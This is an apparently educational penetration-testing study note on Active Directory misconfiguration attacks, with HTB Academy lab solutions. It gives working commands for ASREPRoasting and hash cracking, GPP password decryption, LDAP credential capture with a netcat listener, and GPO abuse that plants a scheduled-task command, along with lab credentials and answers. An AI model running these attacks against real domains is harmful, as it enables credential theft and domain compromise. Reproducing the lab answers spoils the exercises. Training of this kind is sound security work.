---
tags:
  - cpts
  - active-directory
  - misconfigurations
  - exchange
  - asreproasting
  - gpo-abuse
  - gpp
date: "2026-08-14"
status: complete
difficulty: advanced
---

# 🔧 Miscellaneous Misconfigurations

> [!ABSTRACT] Overview
> **Miscellaneous Misconfigurations** represent a broad collection of Active Directory vulnerabilities and attack vectors that may be encountered during assessments. These techniques exploit various design flaws, legacy features, and administrative oversights that can lead to domain compromise. Understanding these diverse attack vectors helps penetration testers think outside the box and discover issues that others might miss.

> [!INFO] Coverage Areas
> - **Exchange-related vulnerabilities:** PrivExchange, dangerous group memberships.
> - **Protocol flaws:** Printer Bug (MS-RPRN), MS14-068 Kerberos.
> - **Legacy features:** GPP passwords, ASREPRoasting.
> - **Administrative oversights:** DNS records, SYSVOL scripts, description fields.
> - **Group Policy abuse:** GPO misconfigurations and exploitation.

---

## 📧 Exchange Related Vulnerabilities

### Exchange Security Model & Group Membership

> [!CHECK] Critical Exchange Groups
> | Group Name | Privileges | Attack Potential |
> |---|---|---|
> | **Exchange Windows Permissions** | Write DACL to domain object | Can grant DCSync privileges to any user. |
> | **Organization Management** | Full Exchange control | Access all mailboxes, modify security groups. |
> | **Account Operators** | Can add accounts to Exchange groups | Lateral movement vector to high-privilege groups. |

> [!ATTENTION] Exchange Windows Permissions Exploitation
> By default, members of the `Exchange Windows Permissions` group have `WriteDACL` privileges over the domain object. 
> **Attack Flow:**
> 1. Identify membership in `Exchange Windows Permissions`.
> 2. Use PowerView (`Add-DomainObjectAcl`) to grant `DCSync` rights to your controlled account.
> 3. Execute DCSync to extract all domain hashes.

### PrivExchange Attack

> [!INFO] Vulnerability Overview
> - **Flaw:** Exchange Server `PushSubscription` feature vulnerability.
> - **Impact:** Any domain user with a mailbox can force the Exchange server to authenticate to an attacker-controlled host.
> - **Privilege:** The Exchange service often runs as SYSTEM and holds `WriteDacl` privileges (pre-2019 CU).
> 
> **Exploitation Process:**
> 1. **Force Auth:** Use `PushSubscription` to coerce the Exchange server.
> 2. **NTLM Relay:** Configure `ntlmrelayx.py` targeting the Domain Controller's LDAP service.
> 3. **Privilege Escalation:** Relay the Exchange machine account's SYSTEM privileges to grant yourself DCSync rights or dump the NTDS database.

---

## 🖨️ Printer Bug (MS-RPRN) & Legacy Kerberos

### Printer Bug (MS-RPRN)

> [!INFO] Protocol Vulnerability
> - **Protocol:** MS-RPRN (Print System Remote Protocol).
> - **Vulnerability:** Abuse of `RpcRemoteFindFirstPrinterChangeNotificationEx`.
> - **Impact:** Force any server with the Print Spooler service enabled to authenticate to an attacker-controlled host over SMB.

> [!EXAMPLE] Enumeration with SecurityAssessment.ps1
> ```powershell
> Import-Module .\SecurityAssessment.ps1
> Get-SpoolStatus -ComputerName ACADEMY-EA-DC01.INLANEFREIGHT.LOCAL
> ```
> 
> **Exploitation Methods:**
> - **LDAP Relay:** Force DC auth -> Relay to LDAP -> Grant RBCD or DCSync rights.
> - **Unconstrained Delegation:** Coerce DC to authenticate to a server with Unconstrained Delegation enabled, capturing the DC's TGT.

### MS14-068 Kerberos Vulnerability

> [!ATTENTION] Kerberos PAC Forging
> - **Vulnerability:** Kerberos Privilege Attribute Certificate (PAC) validation flaw.
> - **Impact:** Standard domain user → Domain Admin privilege escalation.
> - **Mechanism:** Forged PAC is accepted as legitimate by the KDC, allowing an attacker to inject themselves into the Domain Admins group.
> - **Tools:** Python Kerberos Exploitation Kit (PyKEK) or Impacket.
> - **Remediation:** Patching is the *only* defense. Often found on legacy, unpatched DCs.

---

## 🔍 LDAP Sniffing & DNS Enumeration

### Sniffing LDAP Credentials

> [!EXAMPLE] Test Connection Exploitation
> Many web admin consoles, network printers, and legacy apps store LDAP credentials.
> 1. Setup a netcat listener on your attack host: `nc -lvnp 389`
> 2. Modify the application's LDAP settings to point to your IP.
> 3. Trigger the "Test Connection" function.
> 4. Capture the credentials (often transmitted in cleartext via LDAP Simple Bind).

### Enumerating DNS Records with adidnsdump

> [!EXAMPLE] DNS Enumeration
> `adidnsdump` queries AD-integrated DNS zones via LDAP, revealing hidden or non-descriptive hostnames.
> ```bash
> # Basic execution
> adidnsdump -u inlanefreight\\forend ldap://172.16.5.5
> 
> # Resolve unknown records via A queries
> adidnsdump -u inlanefreight\\forend ldap://172.16.5.5 -r
> ```
> **Strategic Value:** Maps obscure hostnames (e.g., `SRV01934`) to their actual purpose (e.g., `JENKINS`), revealing hidden attack surfaces.

---

## 🔐 Administrative Oversights

### Passwords in Description Fields & PASSWD_NOTREQD

> [!EXAMPLE] Description Field Enumeration
> ```powershell
> Get-DomainUser * | Select-Object samaccountname,description | Where-Object {$_.Description -ne $null}
> ```
> *Look for patterns like `*** DO NOT CHANGE *** 3/12/2012: Sunsh1ne4All!`*

> [!EXAMPLE] PASSWD_NOTREQD Enumeration
> Accounts with this UAC flag are not subject to domain password length policies and may have blank or weak passwords.
> ```powershell
> Get-DomainUser -UACFilter PASSWD_NOTREQD | Select-Object samaccountname,useraccountcontrol
> ```

### Credentials in SYSVOL Scripts

> [!EXAMPLE] SYSVOL Share Enumeration
> The SYSVOL share is readable by all authenticated domain users and often contains legacy login scripts with hardcoded credentials.
> ```powershell
> ls \\academy-ea-dc01\SYSVOL\INLANEFREIGHT.LOCAL\scripts
> cat \\academy-ea-dc01\SYSVOL\INLANEFREIGHT.LOCAL\scripts\reset_local_admin_pass.vbs
> ```
> 
> **Example Script Output:**
> ```vbscript
> sUser = "Administrator"
> sPwd = "!ILFREIGHT_L0cALADmin!"
> ```

---

## 🔑 Group Policy Preferences (GPP) Passwords

> [!INFO] GPP Vulnerability Overview
> GPP creates `.xml` files in the SYSVOL share (e.g., `groups.xml`, `services.xml`). These files historically contained passwords encrypted with AES-256, but **Microsoft published the private key** (MS14-025). While patched to prevent *new* GPP passwords, legacy files often remain in SYSVOL.

> [!EXAMPLE] Manual Decryption
> ```bash
> # Decrypt cpassword value from Groups.xml
> gpp-decrypt VPe/o9YRyz2cksnYRbNeQj35w9KxQ5ttbvtRaAVqxaE
> # Output: Password1
> ```

> [!EXAMPLE] Automated Extraction with CrackMapExec
> ```bash
> # Extract GPP passwords
> crackmapexec smb 172.16.5.5 -u forend -p Klmcargo2 -M gpp_password
> 
> # Search for autologon credentials in Registry.xml
> crackmapexec smb 172.16.5.5 -u forend -p Klmcargo2 -M gpp_autologin
> ```

---

## 🎫 ASREPRoasting

> [!INFO] Kerberos Pre-Authentication Bypass
> If an account has **"Do not require Kerberos pre-authentication"** enabled (`DONT_REQ_PREAUTH`), an attacker can request an AS-REP ticket without knowing the password. The AS-REP contains a hash encrypted with the user's password, which can be cracked offline.

> [!EXAMPLE] Enumeration & Extraction
> ```powershell
> # PowerView Enumeration
> Get-DomainUser -PreauthNotRequired | select samaccountname,userprincipalname
> 
> # Rubeus Extraction (Windows)
> .\Rubeus.exe asreproast /user:mmorgan /nowrap /format:hashcat
> 
> # Impacket GetNPUsers.py (Linux)
> GetNPUsers.py INLANEFREIGHT.LOCAL/ -dc-ip 172.16.5.5 -no-pass -usersfile valid_ad_users
> ```

> [!EXAMPLE] Hashcat Offline Cracking
> ```bash
> # Hashcat mode 18200 (Kerberos 5, etype 23, AS-REP)
> hashcat -m 18200 asrep_hashes.txt /usr/share/wordlists/rockyou.txt
> ```

> [!ATTENTION] Forced ASREPRoasting
> If you have `GenericWrite` or `GenericAll` over a target user, you can forcefully enable the `DONT_REQ_PREAUTH` flag, extract the AS-REP hash, crack it, and then revert the flag to maintain stealth.

---

## 🏛️ Group Policy Object (GPO) Abuse

> [!INFO] GPO Attack Potential
> If a user has modification rights over a GPO, they can push malicious configurations to all computers/users linked to that GPO.
> **Common Abuse Techniques:**
> - Add user to Local Administrators group.
> - Create an Immediate Scheduled Task for code execution.
> - Modify Startup/Logon scripts.
> - Grant dangerous User Rights Assignments (e.g., `SeDebugPrivilege`).

> [!EXAMPLE] GPO Enumeration & Permission Analysis
> ```powershell
> # Enumerate all GPOs
> Get-DomainGPO | select displayname
> 
> # Check if Domain Users have dangerous rights over any GPOs
> $sid=Convert-NameToSid "Domain Users"
> Get-DomainGPO | Get-ObjectAcl | ?{$_.SecurityIdentifier -eq $sid}
> 
> # Convert GPO GUID to friendly name
> Get-GPO -Guid 7CA9C789-14CE-46E3-A722-83F4097AF532
> ```

> [!EXAMPLE] Exploitation with SharpGPOAbuse
> ```powershell
> # Add user to local administrators group via GPO
> SharpGPOAbuse.exe --AddLocalAdmin --UserAccount "DOMAIN\user" --GPOName "Target GPO"
> 
> # Create immediate scheduled task for code execution
> SharpGPOAbuse.exe --AddImmediateTask --TaskName "Evil Task" --Command "cmd.exe" --CommandArguments "/c evil_command" --GPOName "Target GPO"
> ```
> *⚠️ OPSEC Warning: GPO changes affect ALL linked objects and are heavily logged. Plan rollback procedures.*

---

## 🎯 HTB Academy Lab Solutions

> [!SUCCESS] Question 1: PASSWD_NOTREQD User
> **Question:** "Find another user with the passwd_notreqd field set. Submit the samaccountname as your answer. The samaccountname starts with the letter 'y'."
> 
> **Solution:**
> ```powershell
> Get-DomainUser -UACFilter PASSWD_NOTREQD | Select-Object samaccountname,useraccountcontrol
> ```
> **Lab Output:**
> ```text
> samaccountname     useraccountcontrol
> --------------     ------------------
> ygroce             PASSWD_NOTREQD, NORMAL_ACCOUNT, DONT_EXPIRE_PASSWORD, DONT_REQ_PREAUTH
> ```
> **✅ Answer:** `ygroce`

> [!SUCCESS] Question 2: ASREPRoasting Attack
> **Question:** "Find another user with the 'Do not require Kerberos pre-authentication setting' enabled. Perform an ASREPRoasting attack against this user, crack the hash, and submit their cleartext password as your answer."
> 
> **Step 1: Extract Hash with Rubeus**
> ```powershell
> .\Rubeus.exe asreproast /user:ygroce /nowrap /format:hashcat
> ```
> 
> **Step 2: Crack with Hashcat**
> ```bash
> hashcat -m 18200 hash.txt -w 3 -O /usr/share/wordlists/rockyou.txt
> ```
> **Hashcat Output:**
> ```text
> $krb5asrep$23$ygroce@INLANEFREIGHT.LOCAL:e3b8fcab...fe50b2cc:Pass@word
> ```
> **✅ Answer:** `Pass@word`

---

## 📊 Key Takeaways

> [!TLDR] Summary of Mastery
> **Technical Mastery Achieved:**
> 1. **Diverse Attack Vectors:** Proficiency with numerous AD misconfiguration types (Exchange, Printer Bug, GPO).
> 2. **Legacy Vulnerability Exploitation:** GPP passwords, ASREPRoasting, MS14-068.
> 3. **Administrative Oversight Discovery:** Passwords in description fields, SYSVOL scripts, DNS records.
> 4. **Group Policy Abuse:** Understanding the GPO security model and exploitation techniques (`SharpGPOAbuse`).
> 
> **Defensive Insights:**
> - **Administrative Training:** Crucial to stop storing passwords in descriptions, SYSVOL scripts, and GPP.
> - **Legacy Cleanup:** Remove old GPP passwords, disable LLMNR/NBT-NS, and patch legacy DCs (MS14-068).
> - **Configuration Reviews:** Regularly audit user account UAC flags (`DONT_REQ_PREAUTH`) and GPO permissions.
> - **Exchange Security:** Restrict `Exchange Windows Permissions` and monitor for PrivExchange/NTLM relay attempts.
> 
> **🔑 Final Thought:** Complete mastery of miscellaneous Active Directory misconfigurations represents comprehensive enterprise penetration testing capabilities. These "edge cases" and administrative oversights often provide the critical missing link to achieve full domain compromise when standard attack paths are blocked!